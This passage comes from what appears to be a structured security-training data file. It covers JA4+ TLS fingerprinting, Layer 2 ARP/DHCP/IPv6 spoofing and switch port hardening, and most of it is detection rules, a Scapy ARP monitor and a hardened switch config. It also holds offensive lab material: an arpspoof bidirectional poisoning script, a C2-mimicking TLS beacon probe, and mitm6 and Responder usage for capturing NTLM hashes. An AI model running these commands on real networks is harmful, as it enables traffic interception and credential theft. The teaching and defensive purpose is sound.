          "A scraper spoofing `User-Agent: Mozilla/5.0` omits `Accept-Language` and `Cookie` (`JA4H=ge11nn040000_...`), while `ssh -D` emits `JA4SSH=c76s76_c140s52_c8s0` instead of interactive `c36s36` keystrokes.",
      },
      {
        title: "JA4X & JA4D: Certificate Structure & DHCP Device Profiling",
        explanation:
          "JA4X hashes the issuer, subject, and extensions OID structure of X.509 certificates (regardless of randomized CN/SAN values) to flag default Cobalt Strike, Sliver, or self-signed C2 server certificates. JA4D profiles DHCP request options to identify rogue OS types joining an 802.1X or guest VLAN.",
        keyMechanism:
          "Structural OID hashing groups threat-actor certificate generators even when every campaign rotates domain names and serial numbers.",
        example:
          "Even after an operator changes Cobalt Strike's CN to `mail.safe.example`, its self-signed cert keeps default OID structure `JA4X=7022c563de38_e745937e849f_000000000000`; `JA4D` flags a Kali laptop spoofing a printer MAC.",
      },
    ],
    practicalExample: {
      title: "Detecting uTLS-Spoofed Malware C2 via JA4 + JA4T Correlation",
      scenario:
        "A Python or Go C2 implant uses a custom TLS client (or uTLS) to mimic a modern browser JA4, but runs from a Linux container or Windows host whose TCP stack (JA4T) and server response (JA4S) betray an automated C2 listener.",
      vulnerableOrAttack: {
        language: "python",
        filename: "mimic_beacon.py",
        code: `# Simulated outbound TLS probe using default Python/OpenSSL stack (easily spotted)
# vs. an implant trying to spoof browser ALPN/SNI while leaving OS TCP options exposed.
import socket
import ssl

ctx = ssl.create_default_context()
ctx.set_alpn_protocols(["h2", "http/1.1"])

with socket.create_connection(("198.51.100.42", 443), timeout=5) as sock:
    with ctx.wrap_socket(sock, server_hostname="cdn.example-edge.net") as ssock:
        ssock.sendall(b"GET /api/v1/telemetry HTTP/1.1\\r\\nHost: cdn.example-edge.net\\r\\n\\r\\n")
        print(ssock.recv(256))`,
        annotation:
          "Even when SNI and ALPN mimic normal CDN traffic, Python's OpenSSL cipher list produces a distinct JA4 (t13d...) and a default OS JA4T that mismatches legitimate corporate browsers.",
      },
      hardenedOrDefense: {
        language: "json",
        filename: "zeek-ja4-correlation.json",
        code: `{
  "detection_rule": "Mismatched Browser JA4 vs Non-Browser JA4T or Rare JA4S",
  "zeek_ssl_event": {
    "uid": "CY8kL21m9pA4sR7",
    "id.orig_h": "10.20.4.55",
    "id.resp_h": "198.51.100.42",
    "ja4": "t13d1516h2_8daaf6152771_e5627efa2ab1",
    "ja4s": "t130200_1302_a56c5b993250",
    "ja4t": "64240_2-4-8-1-3_1460_7",
    "ja4x": "7022c563de38_e745937e849f_64f39f49e013"
  },
  "siem_alert_logic": {
    "condition": "(ja4 not in fleet_baseline_ja4 AND dst_prevalence < 3_hosts) OR (ja4 in approved_chrome_ja4 AND ja4t not in windows_chrome_ja4t) OR ja4x in self_signed_or_rare_issuer",
    "action": "Enrich with EDR process tree (osquery/Sysmon) and block egress if unsigned binary"
  }
}`,
        annotation:
          "Correlating JA4, JA4S, JA4T, and JA4X inside Zeek/SIEM telemetry flags both the naive case (a Python/OpenSSL JA4 that is absent from the fleet baseline and talks to a rare destination) and the spoofed case (a Chrome JA4 riding on a Linux JA4T). Either branch is enough to open an investigation; JA4X is used only when the server certificate is visible (TLS 1.2 or an inspecting proxy).",
      },
      walkthrough: [
        "Enable FoxIO's JA4+ plugin in Zeek or native JA4 output in recent Suricata 7.x/8.x releases on perimeter sensors.",
        "Establish a baseline of known-good JA4 + JA4T pairs for corporate Chrome, Edge, curl, and approved SDKs per OS fleet.",
        "Alert on high-signal anomalies: new JA4 fingerprints appearing on <0.1% of hosts, QUIC/TLS SNI-less outbound flows (prefix t13i...), or Chrome JA4 paired with Linux/Go JA4T.",
        "Feed JA4H into WAF/reverse-proxy telemetry to catch credential-stuffing bots whose HTTP header order contradicts their claimed User-Agent.",
      ],
    },
    caveats: [
      {
        title: "JA4 Is a Family Classifier, Not a Unique Malware Signature",
        detail:
          "Two completely different Go applications compiled with the same standard library share identical JA4 fingerprints. Never auto-block solely on a generic library JA4 without combining JA4S, JA4X, destination prevalence, or EDR process context.",
        example:
          "Blocking `t13d190900_9dc949149365_97f8aa674fd9` (Go `crypto/tls`) after one Sliver incident also breaks legitimate `kubectl`, `terraform`, and internal Go microservices.",
      },
      {
        title: "TLS Interception Proxies Rewrite Client JA4 Downstream",
        detail:
          "If a perimeter sensor sits outside a corporate SSL-inspection proxy, it observes the proxy's outbound JA4 rather than the endpoint's original fingerprint. Deploy JA4 sensors inside the internal egress segment before proxy termination.",
        example:
          "A Zeek sensor placed outside a Squid/Zscaler TLS proxy logs the same proxy `JA4` for 100% of corporate laptops, hiding an infected endpoint's raw Python `JA4` completely.",
      },
      {
        title: "JA4SSH Requires Sufficient Bidirectional Packet Volume",
        detail:
          "Short-lived automated SSH commands (such as single health checks) emit fewer than the 200-packet sampling window and can skew ratio heuristics unless minimum packet thresholds are enforced.",
        example:
          "A 12-packet Ansible `ssh host uptime` check finishes far below the 200-packet `JA4SSH` window, producing noisy packet-ratio metrics unless rules require `pkts >= 200`.",
      },
      {
        title: "JA4+ Licensing Differs Between JA4 and the Rest of the Suite",
        detail:
          "JA4 (TLS client) is BSD 3-Clause, but JA4S, JA4H, JA4L, JA4X, JA4SSH, JA4T and the other JA4+ methods are under the FoxIO License 1.1, which restricts some commercial use. Check the license before embedding them in a product or managed service; internal monitoring is generally permitted.",
        example:
          "A security vendor can ship `JA4` (BSD 3-Clause) inside a commercial appliance freely, but bundling `JA4S`, `JA4H`, or `JA4T` triggers FoxIO License 1.1 commercial licensing.",
      },
    ],
    edgeCases: [
      {
        title: "JA4+ Handling of Encrypted Client Hello (ECH) & QUIC GREASE",
        scenario:
          "Under TLS 1.3 ECH (draft-ietf-tls-esni), the outer ClientHello contains a decoy public SNI (e.g., cloudflare-ech.com) and an encrypted_client_hello extension, while QUIC (q13...) randomizes GREASE values across Initial packets fragmented across UDP datagrams.",
        mitigation:
          "Ensure the sensor strips RFC 8701 GREASE before hashing, records the ECH extension presence in JA4, pairs JA4 with JA4T/JA4S/JA4L (since outer SNI is no longer trustworthy), and reassembles QUIC CRYPTO frames across multi-packet Initial handshakes.",
        example:
          "A QUIC TLS 1.3 handshake (`q13d...`) with ECH puts `cloudflare-ech.com` in the outer SNI and splits CRYPTO frames across two UDP `443` packets, so sensors must reassemble Initial packets and pivot to `JA4`+`JA4S`+`JA4L`.",
      },
      {
        title: "TLS 1.3 Encrypted Certificates Hide JA4X",
        scenario:
          "Unlike TLS 1.2 where server certificates traveled in cleartext, TLS 1.3 encrypts the Server Certificate message, leaving JA4X empty on passive wire sensors.",
        mitigation:
          "Pivot to JA4S (ServerHello cipher + extensions), JA4L latency, and active certificate retrieval from an isolated sandbox probe or internal TLS proxy when investigating suspicious TLS 1.3 destinations.",
        example:
          "Capturing a TLS 1.3 C2 flow on a passive TAP leaves `ja4x=\"-\"` in Zeek `ssl.log` because the server's X.509 certificate rides inside encrypted handshake records.",
      },
      {
        title: "HTTP/2 & HTTP/3 Header Compression / Frame Reordering",
        scenario:
          "JA4H operates cleanly on decrypted HTTP/1.1 headers at an ingress proxy, whereas HTTP/2 HPACK pseudo-headers (:method, :path, :authority) and HTTP/3 QPACK require proxy normalization before computing JA4H.",
        mitigation:
          "Compute JA4H at an HTTP/2-aware reverse proxy (NGINX/Envoy/HAProxy plugin) after HPACK decoding and include pseudo-header ordering in bot scoring.",
        example:
          "An HTTP/2 bot sending `:method`, `:authority`, `:scheme`, `:path` in non-browser order looks identical to HTTP/1.1 after naive proxy translation unless `JA4H` is computed directly from decoded HPACK frames.",
      },
    ],
    detection: [
      {
        source: "Zeek ssl.log / Suricata eve.json tls events with JA4",
        signal:
          "A JA4 seen on fewer than 0.1% of internal hosts in 30 days, connecting to a destination first seen in the last 7 days. Common false positive: newly deployed developer tools and CLI SDKs; resolve by mapping the JA4 to a signed process via EDR.",
        example:
          "Zeek `ssl.log`: `id.orig_h=10.20.4.55 server_name=\"cdn-sync.newdomain.xyz\" ja4=\"t13d1715h2_5b57614c22b0_3d5424432f57\"` where that `ja4` appears on 1 of 2,500 endpoints.",
      },
      {
        source: "Zeek ssl.log joined with JA4T on conn uid",
        signal:
          "Browser-class JA4 (`t13d1516h2_...`) paired with a JA4T whose window/options match Linux or a Go/Python stack on a Windows-only desktop VLAN. This mismatch indicates uTLS impersonation or a relay.",
        example:
          "SIEM join on `uid=CY8kL21m9p`: `ja4=\"t13d1516h2_8daaf6152771_e5627efa2ab1\"` (Chrome) + `ja4t=\"64240_2-4-8-1-3_1460_7\"` (Linux) originating from Windows subnet `10.20.4.0/24`.",
      },
      {
        source: "Zeek ssh.log with JA4SSH",
        signal:
          "Outbound SSH sessions where JA4SSH shows the server sending far more packets than the client for many windows, or sustained non-interactive packet-size modes on a session expected to be interactive. Suggests a reverse shell or SOCKS tunnel over SSH.",
        example:
          "Zeek `ssh.log`: `id.orig_h=10.20.9.14 id.resp_p=22 ja4ssh=\"c76s76_c22s164_c14s0\"` repeating across 15 windows signals a reverse SSH shell or SOCKS tunnel pushing server-driven data.",
      },
      {
        source: "Sensor coverage check (SIEM data-quality dashboard)",
        signal:
          "Share of TLS events with an empty `ja4` field rises above 5%, or JA4 for the corporate proxy dominates all events. The sensor sits on the wrong side of the proxy or the plugin failed after an upgrade.",
        example:
          "SIEM health metric: `count(ja4==null)/count(tls_events)=0.18` or `top_ja4_share=0.94` (`proxy-openssl`) alerts that the tap moved outside TLS inspection or the plugin crashed.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Install the FoxIO ja4 Zeek plugin on a local capture setup, generate traffic from curl, Python requests, Firefox, and ssh -D, and compare their JA4, JA4T, JA4H, and JA4SSH outputs.",
      tools: ["zeek", "suricata", "wireshark", "ja4-zeek-plugin"],
      verificationSteps: [
        "Verify GREASE values are stripped so two consecutive Chrome connections produce the exact same sorted JA4 hash.",
        "Compare JA4T between a Linux client and a Windows client accessing the same HTTPS server.",
        "Run an interactive SSH shell versus an ssh -D SOCKS proxy transfer and inspect the resulting JA4SSH mode and ratio shift.",
        "Run the `mimic_beacon.py` probe against a lab TLS server and confirm the correlation rule fires because its JA4 is absent from the browser baseline; then confirm normal Chrome traffic to the same server does not fire.",
      ],
    },
    relatedIds: [47, 51, 52, 93],
  },
  {
    id: 49,
    slug: "49-layer-2-spoofing",
    stageId: 3,
    title: "Layer 2 Spoofing (ARP / DHCP / DNS Poisoning)",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Send forged ARP, DHCP, or local name lookup replies inside a broadcast domain. Intercept traffic (MITM), fill address pools, or send victims to an attacker gateway.",
    mentalModel:
      "Layer 2 Ethernet switching and IPv4 LAN setup assume all peers cooperate. The Address Resolution Protocol (ARP) is stateless and unauthenticated, so hosts accept any reply and overwrite their cache. DHCP clients take the fastest Offer packet from any responder on the segment. Whoever wins the race to bind an IP or default gateway at Layer 2 then controls all Layer 3 routing on that VLAN.",
    instantExamples: {
      small:
        "Sending forged ARP reply `10.10.50.1 is-at aa:bb:cc:dd:ee:ff` rewrites the victim's `ip neigh` table -> all outbound gateway traffic routes through the attacker's NIC.",
      tricky:
        "Even on an 'IPv4-only' LAN with DHCPv4 snooping locked down, `mitm6` sends an ICMPv6 Router Advertisement with `RDNSS=fe80::dead` and hijacks Windows DNS because Windows prefers IPv6 by default.",
    },
    standards: [
      "MITRE ATT&CK T1557.002 (ARP Cache Poisoning)",
      "MITRE ATT&CK T1557.001 (LLMNR/NBT-NS Poisoning)",
      "MITRE ATT&CK T1557.003 (DHCP Spoofing)",
      "RFC 826 (ARP) & RFC 2131 (DHCP)",
    ],
    subtopics: [
      {
        title: "Gratuitous & Bidirectional ARP Cache Poisoning",
        explanation:
          "An attacker sends forged ARP 'is-at' replies both to the victim (claiming the attacker's MAC owns the default gateway IP) and to the gateway (claiming the attacker's MAC owns the victim's IP). With IP forwarding enabled on the attacker host, traffic flows silently through the attacker for inspection or modification.",
        keyMechanism:
          "ARP has no authentication or request/reply pairing. Most stacks update an existing IP-to-MAC entry when any ARP packet for that IP arrives; Linux ignores unsolicited replies for IPs it has not cached (`arp_accept=0`), which is why attackers target the gateway entry that every host already holds.",
        example:
          "`arpspoof -i eth0 -t 10.10.50.25 -r 10.10.50.1` poisons both sides so `10.10.50.25` sends outbound frames and `10.10.50.1` sends return frames through the attacker; omitting `-r` captures only half the flow.",
      },
      {
        title: "Rogue DHCP Server & DHCP Starvation",
        explanation:
          "An attacker floods the local DHCP server with DISCOVER requests using randomized source MACs (DHCP starvation) until its lease pool is exhausted. A rogue DHCP server on the attacker host then replies to legitimate clients with an attacker-controlled default gateway and DNS server (Option 3 and Option 6).",
        keyMechanism:
          "Clients broadcast DHCPDISCOVER to 255.255.255.255 and accept the first valid DHCPOFFER received, letting a fast rogue responder hijack network configuration.",
        example:
          "Exhausting `10.10.50.100-200` with 101 spoofed-MAC `DHCPDISCOVER` packets silences the real server, letting a rogue responder assign `Option 3 (Router)=10.10.50.66` and `Option 6 (DNS)=10.10.50.66`.",
      },
      {
        title: "IPv6 Rogue Router Advertisement (SLAAC / DHCPv6 DNS Hijack)",
        explanation:
          "Even on IPv4-only corporate networks, modern OSes ship with IPv6 enabled by default and prefer IPv6 over IPv4 (RFC 6724). Sending forged ICMPv6 Router Advertisements (RA) with an RDNSS DNS option silently makes the attacker the victim's preferred IPv6 gateway and DNS server.",
        keyMechanism:
          "Hosts automatically configure SLAAC addresses and DNS resolvers from unauthenticated multicast Router Advertisements unless RA Guard is enforced on switch ports.",
        example:
          "Multicasting one spoofed ICMPv6 RA (`Type 134`) advertising `fd00:1337::/64` and `RDNSS` makes every unhardened Windows workstation send `wpad` and internal DNS queries to the attacker over IPv6.",
      },
      {
        title: "Local Broadcast Name Poisoning & WPAD Hijacking",
        explanation:
          "When DNS fails to resolve an internal name, Windows/macOS endpoints fall back to multicast/broadcast LLMNR (UDP 5355), NBT-NS (UDP 137), and mDNS (UDP 5353). Attackers answer these queries (including 'wpad') to force NTLMv2 authentication or proxy traffic through a rogue host.",
        keyMechanism:
          "Multicast fallback protocols assume any local peer answering a hostname query is authoritative, exposing NetNTLMv2 challenges or cleartext HTTP proxy requests.",
        example:
          "A user mistypes `\\\\filesrv01\\share` as `\\\\filsrv01\\share`; DNS returns `NXDOMAIN`, Windows multicasts LLMNR on `UDP/5355`, and Responder replies with the attacker IP to capture the user's NetNTLMv2 hash.",
      },
    ],
    practicalExample: {
      title: "Authorized Lab ARP MITM Detection & Packet Forensics",
      scenario:
        "During an internal penetration test in an isolated VLAN (10.10.50.0/24), an operator tests whether switch ports allow ARP spoofing against the gateway (10.10.50.1) and demonstrates the detection telemetry defenders see on the wire.",
      vulnerableOrAttack: {
        language: "bash",
        filename: "arp-spoof-test.sh",
        code: `# Authorized isolated lab test only: enable kernel forwarding and test ARP spoofing
sysctl -w net.ipv4.ip_forward=1

# Poison victim (10.10.50.25) and gateway (10.10.50.1) bidirectionally via bettercap or arpspoof
# Victim caches gateway IP -> attacker MAC; gateway caches victim IP -> attacker MAC
arpspoof -i eth0 -t 10.10.50.25 -r 10.10.50.1 &

# Simultaneously verify via tcpdump whether cleartext or TLS SNI traffic traverses attacker NIC
tcpdump -i eth0 -nn 'host 10.10.50.25 and (port 80 or port 389 or port 445)'`,
        annotation:
          "Demonstrates bidirectional ARP poisoning in a flat unhardened VLAN where switch ports lack Dynamic ARP Inspection.",
      },
      hardenedOrDefense: {
        language: "python",
        filename: "arp_anomaly_detector.py",
        code: `#!/usr/bin/env python3
"""Passive L2 ARP-spoofing monitor for Linux/SPAN interfaces using Scapy."""
from collections import defaultdict
from scapy.all import ARP, Ether, sniff

# Track known IP -> MAC bindings and gratuitous ARP bursts
ip_mac_map: dict[str, set[str]] = defaultdict(set)
TRUSTED_GATEWAY = ("10.10.50.1", "00:1a:2b:3c:4d:5e")

def inspect_arp(pkt) -> None:
    if not pkt.haslayer(ARP) or pkt[ARP].op not in (1, 2):  # requests and replies both update caches
        return
    src_ip = pkt[ARP].psrc
    src_mac = pkt[ARP].hwsrc.lower()
    eth_mac = pkt[Ether].src.lower()

    if src_mac != eth_mac:
        print(f"[ALERT] Ethernet/ARP MAC mismatch: eth={eth_mac} arp={src_mac} ip={src_ip}")
    if src_ip == TRUSTED_GATEWAY[0] and src_mac != TRUSTED_GATEWAY[1]:
        print(f"[CRITICAL] Gateway ARP spoof detected! ip={src_ip} rogue_mac={src_mac}")
    ip_mac_map[src_ip].add(src_mac)
    if len(ip_mac_map[src_ip]) > 1:
        print(f"[ALERT] Multiple MACs claiming {src_ip}: {sorted(ip_mac_map[src_ip])}")

sniff(iface="eth0", filter="arp", prn=inspect_arp, store=False)`,
        annotation:
          "Detects ARP cache poisoning by checking Ethernet-to-ARP header consistency, gateway MAC pinning, and IP-to-multi-MAC collisions (hardware prevention requires Technique #50).",
      },
      walkthrough: [
        "Confirm whether the test VLAN enforces port isolation or Dynamic ARP Inspection by observing if spoofed ARP replies reach the peer.",
        "Enable IP forwarding before spoofing so the victim does not experience an immediate denial-of-service outage.",
        "On the defensive monitoring host, observe duplicate MAC claims for 10.10.50.1 and mismatched Ethernet source vs. ARP sender MAC fields.",
        "Remediate permanently at the switch access layer with DHCP Snooping, DAI, RA Guard, and 802.1X rather than relying solely on passive host alerts.",
      ],
    },
    caveats: [
      {
        title: "Modern TLS & SMB Signing Limit Cleartext Interception Even After MITM",
        detail:
          "Successful ARP or DHCP poisoning captures network paths, not encrypted payloads: HSTS preloading stops SSLstrip on major domains, and SMB/LDAP signing rejects relayed authentication. Attacks primarily target legacy cleartext protocols, downgrade paths, or availability.",
        example:
          "After ARP poisoning `10.10.50.25`, `sslstrip` fails on HSTS-preloaded `login.microsoftonline.com` and SMB relay to a Domain Controller fails because `RequireSecuritySignature=1` rejects unsigned NTLM.",
      },
      {
        title: "Half-Duplex Spoofing & Unchecked Forwarding Cause Noticeable Latency or Outages",
        detail:
          "Spoofing a busy gateway without hardware NIC throughput or missing bidirectional (-r) flags drops return packets or triggers duplicate-IP popups on endpoints, exposing the test immediately.",
        example:
          "Running `arpspoof` while `net.ipv4.ip_forward=0` blackholes `10.10.50.25` immediately, and relaying 1 Gbps of VLAN backup traffic through a 100 Mbps laptop NIC spikes latency and triggers outage tickets.",
      },
      {
        title: "IPv6 Attacks Succeed on 'IPv4-Only' Networks",
        detail:
          "Organizations that disable DHCPv4 spoofing but ignore IPv6 frequently leave endpoints vulnerable to mitm6 because Windows defaults to querying DHCPv6/DNS over link-local IPv6 even when no corporate IPv6 router exists.",
        example:
          "A campus switch enforces IPv4 DHCP Snooping and DAI on VLAN 20, yet lacks IPv6 RA Guard, so `mitm6 -d corp.local` silently becomes the preferred DNS server for every Windows 11 laptop in seconds.",
      },
    ],
    edgeCases: [
      {
        title: "Wireless Client Isolation & Private VLANs (PVLANs)",
        scenario:
          "On enterprise Wi-Fi with client isolation or wired switches using PVLAN Isolated ports, peer-to-peer ARP replies are dropped at the AP/switch, blocking direct host-to-host ARP spoofing.",
        mitigation:
          "Verify whether the AP/switch drops ARP broadcast forwarding between peer ports while still guarding the uplink gateway port against spoofed ARP replies.",
        example:
          "On corporate Wi-Fi with AP client isolation enabled, `arpspoof -t 10.10.50.25 10.10.50.1` never reaches `10.10.50.25`, though an unguarded uplink still permits spoofing the gateway without DAI.",
      },
      {
        title: "HSRP / VRRP Virtual Gateway MAC Transitions",
        scenario:
          "During legitimate high-availability router failover (HSRP/VRRP), the gateway IP sends gratuitous ARPs shifting to the standby router's virtual or physical MAC, firing false-positive ARP spoofing alerts.",
        mitigation:
          "Allowlist known HSRP (00:00:0c:07:ac:XX) and VRRP (00:00:5e:00:01:XX) virtual MACs in IDS/DAI policies and correlate failover events with router syslog.",
        example:
          "When primary router `R1` fails over to standby `R2`, `10.10.50.1` shifts to VRRP virtual MAC `00:00:5e:00:01:0a` via gratuitous ARP, triggering false-positive spoofing alerts unless allowlisted.",
      },
      {
        title: "Gratuitous ARP During Container / VM Live Migration",
        scenario:
          "Proxmox, ESXi, or Kubernetes CNI migrations legitimately announce an IP moving to a new virtual NIC MAC on the same trunk VLAN.",
        mitigation:
          "Scope ARP spoofing alarms strictly to user-access edge VLANs and exclude hypervisor/CNI management trunks where MAC mobility is expected.",
        example:
          "Live-migrating `web-vm-04` (`10.20.10.40`) from ESXi host 1 to host 2 emits a gratuitous ARP announcing a new vNIC MAC on the server trunk, tripping unscoped ARP-spoof detectors.",
      },
    ],
    detection: [
      {
        source: "arpwatch / Scapy monitor syslog on a SPAN of the access VLAN",
        signal:
          "`flip flop` or `changed ethernet address` events for the default gateway IP, or one MAC claiming more than two IPs within 60 seconds. Common false positive: HSRP/VRRP failover and VM live migration; suppress known virtual MACs and hypervisor trunks.",
        example:
          "Syslog from `arpwatch`: `flip flop 10.10.50.1 aa:bb:cc:dd:ee:ff (00:1a:2b:3c:4d:5e) eth0` shows the gateway IP bouncing between the real router MAC and a rogue MAC.",
      },
      {
        source: "Switch syslog (DAI / DHCP Snooping drop messages)",
        signal:
          "`%SW_DAI-4-DHCP_SNOOPING_DENY` or `%DHCP_SNOOPING-5-DHCP_SNOOPING_UNTRUSTED_PORT` from a user access port. Any hit is a spoofing attempt or a misconfigured device acting as a DHCP server.",
        example:
          "Switch syslog: `%SW_DAI-4-DHCP_SNOOPING_DENY: 1 Invalid ARPs (Res) on Gi1/0/12, vlan 20.([aa:bb:cc:dd:ee:ff/10.10.50.1/00:11:22:33:44:55/10.10.50.25])`.",
      },
      {
        source: "Zeek dhcp.log and ICMPv6 RA capture",
        signal:
          "DHCPOFFER/ACK where `server_addr` is not in the approved DHCP server list, or Router Advertisements with an RDNSS option on a VLAN that has no IPv6 router. Both indicate a rogue DHCP or mitm6-style RA.",
        example:
          "Zeek `dhcp.log`: `server_addr=10.10.50.66 assigned_addr=10.10.50.112 msg_types=[\"DISCOVER\",\"OFFER\"]` where `10.10.50.66` is absent from the approved DHCP server list.",
      },
      {
        source: "Windows DNS Client / network sensor for LLMNR (UDP 5355) and NBT-NS (UDP 137)",
        signal:
          "LLMNR or NBT-NS responses for names like `wpad` or mistyped shares coming from a host that is not a domain controller or DNS server. Followed by NTLM authentication to that host, it indicates poisoning.",
        example:
          "Packet log: `src=10.10.50.66 udp.srcport=5355 dst=10.10.50.25 llmnr.qry.name=\"wpad\" ans=10.10.50.66` followed 10ms later by `TCP/80 GET /wpad.dat` and HTTP `407 NTLM`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Build a 3-node virtual bridge lab (Victim, Gateway, Attacker) in Linux network namespaces or GNS3, execute an ARP spoofing test, and verify detection via the Python Scapy monitor and Wireshark ARP expert alerts.",
      tools: ["wireshark", "scapy", "tcpdump", "responder", "arpwatch"],
      verificationSteps: [
        "Verify ip neigh on the victim shifts the gateway MAC to the attacker namespace during the test.",
        "Confirm Wireshark flags 'Duplicate IP address detected' and the Python monitor prints a CRITICAL gateway alert.",
        "Restore static ARP entries or switch DAI and confirm spoofed ARP replies are dropped.",
        "Disable LLMNR and NBT-NS via Group Policy (or `systemd-resolved` `LLMNR=no` on Linux lab hosts) and confirm a lookup of a nonexistent name no longer emits multicast queries on UDP 5355 or broadcasts on UDP 137.",
      ],
    },
    relatedIds: [47, 50, 58, 61],
  },
  {
    id: 50,
    slug: "50-switch-port-hardening",
    stageId: 3,
    title: "Switch Port Hardening (DAI, DHCP Snooping, IP Source Guard, 802.1X)",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Stop rogue LAN devices and Layer 2 spoofing on wired and wireless access ports with IEEE 802.1X EAP-TLS, DHCP Snooping, Dynamic ARP Inspection (DAI), IP Source Guard, and IPv6 RA Guard.",
    mentalModel:
      "Access switches form the physical trust boundary of a campus or data center network. Do not trust any device that plugs into an Ethernet jack. Build an ordered state machine instead. First authenticate the endpoint with 802.1X. Next, DHCP Snooping accepts leases only from trusted uplink ports and fills a binding table. Last, Dynamic ARP Inspection (DAI) and IP Source Guard check every ARP frame and IP packet from untrusted ports against that table.",
    instantExamples: {
      small:
        "Enabling `ip dhcp snooping vlan 20` and `ip arp inspection vlan 20` makes `Gi1/0/12` drop a rogue `10.10.50.1 is-at aa:bb:...` ARP frame at wire speed because it mismatches the snooping table.",
      tricky:
        "A switch reboot wipes RAM snooping bindings while connected PCs keep cached leases, so DAI drops every workstation's ARP traffic for hours unless `ip dhcp snooping database flash:dhcp-snooping.db` is set.",
    },
    standards: [
      "IEEE 802.1X-2020 (Port-Based Network Access Control)",
      "RFC 5216 (EAP-TLS) & TLS 1.3 EAP-TLS (RFC 9190)",
      "MITRE D3FEND D3-NTF (Network Traffic Filtering)",
      "CIS Network Device Benchmarks",
    ],
    subtopics: [
      {
        title: "IEEE 802.1X Port Authentication (EAP-TLS & MAB Fallback)",
        explanation:
          "Before forwarding normal data frames, the switch (Authenticator) blocks all non-EAPOL traffic and challenges the endpoint (Supplicant) via RADIUS/ISE/ClearPass (Authentication Server). Certificate-based EAP-TLS authenticates both machine and user without shared passwords, while MACsec (802.1AE) optionally encrypts Layer 2 frames hop-by-hop.",
        keyMechanism:
          "Unauthorized ports remain in Controlled Port unauthorized state, admitting only EAPOL frames until RADIUS returns Access-Accept and dynamic VLAN/ACL assignments.",
        example:
          "Plugging an unknown laptop into `Gi1/0/12` with `authentication port-control auto` drops all IP and ARP traffic; only `EAPOL` frames reach RADIUS until a valid machine cert earns `Access-Accept`.",
      },
      {
        title: "DHCP Snooping & Binding Table Construction",
        explanation:
          "Switches mark uplink ports toward legitimate DHCP servers as Trusted and all user-facing access ports as Untrusted. Any DHCPOFFER or DHCPACK arriving on an untrusted port is dropped, while legitimate leases populate a MAC-IP-VLAN-Port snooping binding table with rate limiting.",
        keyMechanism:
          "Intercepting DHCP exchanges builds an exact hardware-enforced mapping of which MAC and IP belong to each physical port.",
        example:
          "With uplink `Gi1/0/48` set to `ip dhcp snooping trust` and `Gi1/0/12` untrusted, a rogue `DHCPOFFER` on `Gi1/0/12` is dropped while a real `DHCPACK` writes `(MAC, 10.20.0.45, VLAN 20, Gi1/0/12)` into the table.",
      },
      {
        title: "Dynamic ARP Inspection (DAI) & IP Source Guard (IPSG)",
        explanation:
          "DAI intercepts every ARP packet on untrusted ports and verifies the sender MAC and sender IP match the DHCP Snooping binding table (plus optional ARP ACLs for static hosts), dropping forged replies immediately. IP Source Guard extends the same binding check to every Layer 3 IPv4 packet's source IP/MAC.",
        keyMechanism:
          "Hardware TCAM entries generated from the DHCP Snooping table enforce per-port source IP and ARP integrity at wire speed.",
        example:
          "DAI drops any ARP on `Gi1/0/12` whose sender IP is not `10.20.0.45`, and `ip verify source` programs a hardware TCAM filter that drops spoofed IPv4 data packets claiming `10.20.0.1` as well.",
      },
      {
        title: "IPv6 First-Hop Security (RA Guard & DHCPv6 Guard) & BPDU Guard",
        explanation:
          "To prevent IPv6 rogue Router Advertisements (mitm6/thc-ipv6) and Spanning Tree root-bridge hijacking, access ports enforce IPv6 RA Guard (dropping Router Advertisements from untrusted ports) and STP BPDU Guard (err-disabling any edge port that emits Spanning Tree BPDUs).",
        keyMechanism:
          "Protocol-specific edge filters ensure user access ports can act only as leaf hosts, never as IPv6 routers, DHCP servers, or STP root switches.",
        example:
          "Attaching `ipv6 nd raguard attach-policy HOST-ONLY` drops `mitm6` Router Advertisements on `Gi1/0/12`, while `spanning-tree bpduguard enable` err-disables the port the instant a rogue switch sends one STP BPDU.",
      },
    ],
    practicalExample: {
      title: "Hardening Access Switch Ports Against Rogue DHCP, ARP Poisoning & Unauthorized Devices",
      scenario:
        "A network security engineer remediates an open-port campus switch configuration where any rogue laptop or Raspberry Pi dropbox could plug in, claim a static IP, spoof ARP, and launch rogue DHCP/RA attacks.",
      vulnerableOrAttack: {
        language: "plaintext",
        filename: "switch-unhardened.cfg",
        code: `! Vulnerable default access-switch configuration
interface GigabitEthernet1/0/12
 description Workstation Port
 switchport mode access
 switchport access vlan 20
 spanning-tree portfast
! Missing: 802.1X EAP-TLS, DHCP Snooping, DAI, IP Source Guard,
! IPv6 RA Guard, and BPDU Guard. Any plugged-in dropbox gets full VLAN 20 access.`,
        annotation:
          "A bare access port with PortFast alone permits immediate Layer 2 connectivity, rogue DHCP servers, ARP poisoning, and STP topology manipulation.",
      },
      hardenedOrDefense: {
        language: "plaintext",
        filename: "switch-hardened.cfg",
        code: `! Hardened Cisco IOS-XE style access configuration
aaa new-model
aaa authentication dot1x default group radius
aaa authorization network default group radius
dot1x system-auth-control
!
ip dhcp snooping
ip dhcp snooping vlan 20
no ip dhcp snooping information option
ip dhcp snooping database flash:dhcp-snooping.db
!
ip arp inspection vlan 20
ip arp inspection validate src-mac dst-mac ip
!
ipv6 nd raguard policy HOST-ONLY
 device-role host
!
interface GigabitEthernet1/0/48
 description Uplink to Core / Authorized DHCP Server
 switchport mode trunk
 ip dhcp snooping trust
 ip arp inspection trust
!
interface GigabitEthernet1/0/12
 description Hardened Workstation Port (802.1X + L2 Guards)
 switchport mode access
 switchport nonegotiate
 switchport access vlan 20
 authentication host-mode multi-auth
 authentication port-control auto
 dot1x pae authenticator
 spanning-tree portfast
 spanning-tree bpduguard enable
 ip dhcp snooping limit rate 15
 ip arp inspection limit rate 15
 ip verify source
 ipv6 nd raguard attach-policy HOST-ONLY`,
        annotation:
          "Enables AAA and `dot1x system-auth-control` (without them the per-port 802.1X commands do nothing), persists the DHCP Snooping binding database, disables DTP trunk negotiation, and combines 802.1X port authentication, untrusted DHCP rate-limiting, DAI header validation, IP Source Guard, BPDU Guard, and IPv6 RA Guard while trusting only the core uplink.",
      },
      walkthrough: [
        "Enable DHCP Snooping globally and per user VLAN, trusting only verified uplink trunk ports toward legitimate DHCP servers.",
